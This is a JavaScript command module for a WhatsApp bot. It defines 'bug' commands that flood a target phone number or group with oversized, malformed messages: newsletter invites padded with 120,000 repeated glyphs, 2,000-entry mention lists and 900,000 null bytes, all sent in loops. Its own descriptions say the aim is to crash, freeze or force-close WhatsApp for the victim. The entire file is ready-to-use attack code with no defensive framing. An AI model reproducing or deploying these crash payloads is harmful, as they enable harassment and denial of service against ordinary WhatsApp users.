// Powered by Mr Frank
const { generateWAMessageFromContent, proto } = require("@whiskeysockets/baileys");
const config = require("../config.js");
const callback = (delay) => new Promise((resolve) => setTimeout(resolve, delay));
async function sendHelper(sock, arg) {
  try {
    const newsletterInfo = {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "33333333333333333@newsletter",
            newsletterName: "Mode Rusuh😹" + "ꦾ".repeat(120000),
            jpegThumbnail: "",
            caption: "ꦽ".repeat(120000) + "@0".repeat(120000),
            inviteExpiration: Date.now() + 1814400000,
          },
        },
      },
    };
    await sock.relayMessage(arg, newsletterInfo, {
      userJid: arg,
    });
  } catch (err) {}
}
async function sendHelper2(sock, arg) {
  try {
    const newsletterInfo = {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "33333333333333333@newsletter",
            newsletterName: "💀KILL GC💀" + "ꦾ".repeat(120000),
            jpegThumbnail: "",
            caption: "ꦽ".repeat(120000) + "@0".repeat(120000),
            inviteExpiration: Date.now() + 1814400000,
          },
        },
      },
    };
    await sock.relayMessage(arg, newsletterInfo, {
      userJid: arg,
    });
  } catch (err) {}
}
async function sendHelper3(sock, arg) {
  try {
    const repeatResult = "ោ៝".repeat(20000);
    const repeatResult2 = "ꦾ".repeat(20000);
    const newsletterInfo = {
      newsletterAdminInviteMessage: {
        newsletterJid: "1234567891234@newsletter",
        newsletterName: "Blank Attack" + "ោ៝".repeat(20000),
        caption: "Blank" + repeatResult + repeatResult2 + "ោ៝".repeat(20000),
        inviteExpiration: "90000",
        contextInfo: {
          participant: "0@s.whatsapp.net",
          remoteJid: "status@broadcast",
          mentionedJid: ["0@s.whatsapp.net", "13135550002@s.whatsapp.net"],
        },
      },
    };
    await sock.relayMessage(arg, newsletterInfo, {
      participant: {
        jid: arg,
      },
      messageId: null,
    });
  } catch (err) {}
}
async function sendHelper4(sock, arg) {
  try {
    for (let count = 0; count < 75; count++) {
      const wamessage = generateWAMessageFromContent(
        arg,
        {
          interactiveResponseMessage: {
            contextInfo: {
              mentionedJid: Array.from(
                {
                  length: 2000,
                },
                (arg2, arg3) => "6285983729" + (arg3 + 1) + "@s.whatsapp.net",
              ),
            },
            body: {
              text: "\0".repeat(200),
              format: "DEFAULT",
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson:
                '{"values":{"in_pin_code":"999999","building_name":"saosinx","landmark_area":"X","address":"Yd7","tower_number":"Y7d","city":"chindo","name":"d7y","phone_number":"999999999999","house_number":"xxx","floor_number":"xxx","state":"D | ' +
                "\0".repeat(900000) +
                '"}}',
              version: 3,
            },
          },
        },
        {},
      );
      const options = {
        message: wamessage.message,
      };
      const options2 = {
        groupStatusMessageV2: options,
      };
      await sock.relayMessage(arg, options2, {
        messageId: wamessage.key.id,
        participant: {
          jid: arg,
        },
      });
    }
  } catch (err) {}
}
async function sendHelper5(sock, arg) {
  try {
    for (let count = 0; count < 75; count++) {
      const wamessage = generateWAMessageFromContent(
        arg,
        {
          interactiveResponseMessage: {
            contextInfo: {
              mentionedJid: Array.from(
                {
                  length: 2000,
                },
                (arg2, arg3) => "6285983729" + (arg3 + 1) + "@s.whatsapp.net",
              ),
            },
            body: {
              text: "\0".repeat(200),
              format: "DEFAULT",
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson:
                '{"values":{"in_pin_code":"999999","building_name":"saosinx","landmark_area":"X","address":"Yd7","tower_number":"Y7d","city":"chindo","name":"d7y","phone_number":"999999999999","house_number":"xxx","floor_number":"xxx","state":"D | ' +
                "\0".repeat(900000) +
                '"}}',
              version: 3,
            },
          },
        },
        {},
      );
      const options = {
        message: wamessage.message,
      };
      const options2 = {
        groupStatusMessageV2: options,
      };
      await sock.relayMessage(arg, options2, {
        messageId: wamessage.key.id,
        participant: {
          jid: arg,
        },
      });
    }
  } catch (err) {}
}
async function fn(arg, arg2) {
  for (let count = 0; count < 60; count++) {
    await sendHelper2(arg, arg2);
    await sendHelper(arg, arg2);
    await sendHelper3(arg, arg2);
  }
}
async function sendHelper6(sock, arg) {
  try {
    const newsletterInfo = {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "33333333333333333@newsletter",
            newsletterName: "*SUBZERO CRASHER KILL GROUP*" + "ꦾ".repeat(120000),
            jpegThumbnail: "",
            caption: "ꦽ".repeat(120000) + "@0".repeat(120000),
            inviteExpiration: Date.now() + 1814400000,
          },
        },
      },
      contextInfo: {
        mentionedJid: Array.from(
          {
            length: 5,
          },
          () => "0@s.whatsapp.net",
        ),
        groupMentions: [
          {
            groupJid: "0@s.whatsapp.net",
            groupSubject: "SubZero",
          },
        ],
      },
    };
    await sock.relayMessage(arg, newsletterInfo, {
      userJid: arg,
    });
  } catch (err) {}
}
module.exports = [
  {
    command: "buggc",
    aliases: ["xgroup", "crashgc", "cyberkillgc", "blankgc"],
    category: "bug",
    description: "Crash/destroy a WhatsApp group (owner only)",
    usage: ".buggc",
    ownerOnly: true,
    groupOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const content = {
        text: "💀",
        key: msg.key,
      };
      const options = {
        react: content,
      };
      await sock.sendMessage(chatId, options);
      const content2 = {
        text: "💀 *" + config.botName + " — Bug System*\n\n> Initiating group crash sequence...",
      };
      const sendOptions = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content2, sendOptions);
      for (let count = 0; count < 20; count++) {
        await fn(sock, chatId);
        await callback(2000);
        await fn(sock, chatId);
      }
    },
  },
  {
    command: "bugvampire",
    aliases: ["vampirebug", "vbug"],
    category: "bug",
    description: "Vampire group bug attack (owner only)",
    usage: ".bugvampire",
    ownerOnly: true,
    groupOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const content = {
        text: "🧛",
        key: msg.key,
      };
      const options = {
        react: content,
      };
      await sock.sendMessage(chatId, options);
      const content2 = {
        text: "🧛 *" + config.botName + " — Vampire Bug*\n\n> Initiating vampire attack...",
      };
      const sendOptions = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content2, sendOptions);
      for (let count = 0; count < 10; count++) {
        await sendHelper6(sock, chatId);
        await sendHelper4(sock, chatId);
        await sendHelper5(sock, chatId);
        await callback(1500);
      }
    },
  },
  {
    command: "bugblank",
    aliases: ["blankbug", "blank"],
    category: "bug",
    description: "Send blank crash to group (owner only)",
    usage: ".bugblank",
    ownerOnly: true,
    groupOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const content = {
        text: "⬛",
        key: msg.key,
      };
      const options = {
        react: content,
      };
      await sock.sendMessage(chatId, options);
      const content2 = {
        text: "⬛ *" + config.botName + " — Blank Bug*\n\n> Initiating blank attack...",
      };
      const sendOptions = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content2, sendOptions);
      for (let count = 0; count < 15; count++) {
        await sendHelper3(sock, chatId);
        await sendHelper4(sock, chatId);
        await sendHelper5(sock, chatId);
        await sendHelper(sock, chatId);
        await callback(1500);
      }
    },
  },
  {
    command: "bugmenu",
    aliases: ["buglist", "bugs"],
    category: "bug",
    description: "Show all bug commands",
    usage: ".bugmenu",
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const text = config.prefix || ".";
      const value =
        "╔══════════════════╗\n║  *" +
        config.botName +
        " — BUG MENU*\n╚══════════════════╝\n\n🔴 *Group Bug Commands* _(Owner Only)_\n┌─────────────────────\n│❖ " +
        text +
        "buggc\n│❖ " +
        text +
        "xgroup\n│❖ " +
        text +
        "crashgc\n│❖ " +
        text +
        "cyberkillgc\n│❖ " +
        text +
        "blankgc\n│❖ " +
        text +
        "bugvampire\n│❖ " +
        text +
        "bugblank\n└─────────────────────\n\n💀 *Individual Crash Commands* _(Owner Only)_\n┌─────────────────────\n│❖ " +
        text +
        "cyberdestroy <number>\n│❖ " +
        text +
        "crash <number>\n│❖ " +
        text +
        "delay <number>\n│❖ " +
        text +
        "delayhard <number>\n│❖ " +
        text +
        "cyberclose <number>\n│❖ " +
        text +
        "bruteclose <number>\n└─────────────────────\n\n> _All bug commands require Owner permission_\n\n> " +
        config.footer;
      const content = {
        text: value,
      };
      const sendOptions = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content, sendOptions);
      const content2 = {
        text: "💀",
        key: msg.key,
      };
      const options = {
        react: content2,
      };
      await sock.sendMessage(chatId, options);
    },
  },
  {
    command: "cyberdestroy",
    aliases: ["cyber-destroy", "xdestroy"],
    category: "bug",
    description: "Full crash attack on a target number",
    usage: ".cyberdestroy <number>",
    ownerOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const sendOptions = {
        quoted: msg,
      };
      if (!args[0]) {
        return sock.sendMessage(
          chatId,
          {
            text: "📌 *Usage:* .cyberdestroy 2637196xxxxx",
          },
          sendOptions,
        );
      }
      const cleanNumber = args[0].replace(/[^0-9]/g, "");
      const text = cleanNumber + "@s.whatsapp.net";
      const content = {
        text: "💀 *Target:* " + cleanNumber + "\n⚡ *Full attack initiated...*",
      };
      const sendOptions2 = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content, sendOptions2);
      for (let count = 0; count < 5; count++) {
        await sendHelper(sock, text);
        await callback(800);
        await sendHelper2(sock, text);
        await callback(800);
        await sendHelper3(sock, text);
        await callback(800);
      }
      const content2 = {
        text: "✅ *Attack completed on " + cleanNumber + "*",
      };
      const sendOptions3 = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content2, sendOptions3);
      const content3 = {
        text: "🥶",
        key: msg.key,
      };
      const options = {
        react: content3,
      };
      await sock.sendMessage(chatId, options);
    },
  },
  {
    command: "crash",
    aliases: ["delay", "cyberinvis", "freeze"],
    category: "bug",
    description: "Crash/freeze a target number",
    usage: ".crash <number>",
    ownerOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const sendOptions = {
        quoted: msg,
      };
      if (!args[0]) {
        return sock.sendMessage(
          chatId,
          {
            text: "📌 *Usage:* .crash 2637196xxxxx",
          },
          sendOptions,
        );
      }
      const cleanNumber = args[0].replace(/[^0-9]/g, "");
      const text = cleanNumber + "@s.whatsapp.net";
      const content = {
        text: "💀 *Target:* " + cleanNumber + "\n⚡ *Crash initiated...*",
      };
      const sendOptions2 = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content, sendOptions2);
      for (let count = 0; count < 3; count++) {
        await sendHelper(sock, text);
        await callback(600);
        await sendHelper2(sock, text);
        await callback(600);
      }
      const content2 = {
        text: "🥶",
        key: msg.key,
      };
      const options = {
        react: content2,
      };
      await sock.sendMessage(chatId, options);
    },
  },
  {
    command: "delayhard",
    aliases: ["hardcrash", "harddelay"],
    category: "bug",
    description: "Hard crash attack (multiple rounds) on target",
    usage: ".delayhard <number>",
    ownerOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const sendOptions = {
        quoted: msg,
      };
      if (!args[0]) {
        return sock.sendMessage(
          chatId,
          {
            text: "📌 *Usage:* .delayhard 2637196xxxxx",
          },
          sendOptions,
        );
      }
      const cleanNumber = args[0].replace(/[^0-9]/g, "");
      const text = cleanNumber + "@s.whatsapp.net";
      const content = {
        text: "💀 *Target:* " + cleanNumber + "\n⚡ *Hard attack initiated...*",
      };
      const sendOptions2 = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content, sendOptions2);
      for (let count = 0; count < 8; count++) {
        await sendHelper2(sock, text);
        await callback(400);
        await sendHelper(sock, text);
        await callback(400);
        await sendHelper3(sock, text);
        await callback(400);
      }
      const content2 = {
        text: "😈",
        key: msg.key,
      };
      const options = {
        react: content2,
      };
      await sock.sendMessage(chatId, options);
    },
  },
  {
    command: "cyberclose",
    aliases: ["bruteclose", "metaclose", "close-zapp", "forceclose"],
    category: "bug",
    description: "Force-close WhatsApp on target number",
    usage: ".cyberclose <number>",
    ownerOnly: true,
    async handler(sock, msg, args, extra) {
      const chatId = extra.chatId || msg.key.remoteJid;
      const sendOptions = {
        quoted: msg,
      };
      if (!args[0]) {
        return sock.sendMessage(
          chatId,
          {
            text: "📌 *Usage:* .cyberclose 2637196xxxxx",
          },
          sendOptions,
        );
      }
      const cleanNumber = args[0].replace(/[^0-9]/g, "");
      const text = cleanNumber + "@s.whatsapp.net";
      const content = {
        text: "💀 *Target:* " + cleanNumber + "\n⚡ *Force-close attack initiated...*",
      };
      const sendOptions2 = {
        quoted: msg,
      };
      await sock.sendMessage(chatId, content, sendOptions2);
      for (let count = 0; count < 7; count++) {
        await sendHelper3(sock, text);
        await callback(500);
        await sendHelper2(sock, text);
        await callback(500);
      }
      const content2 = {
        text: "🥶",
        key: msg.key,
      };
      const options = {
        react: content2,
      };
      await sock.sendMessage(chatId, options);
    },
  },
];
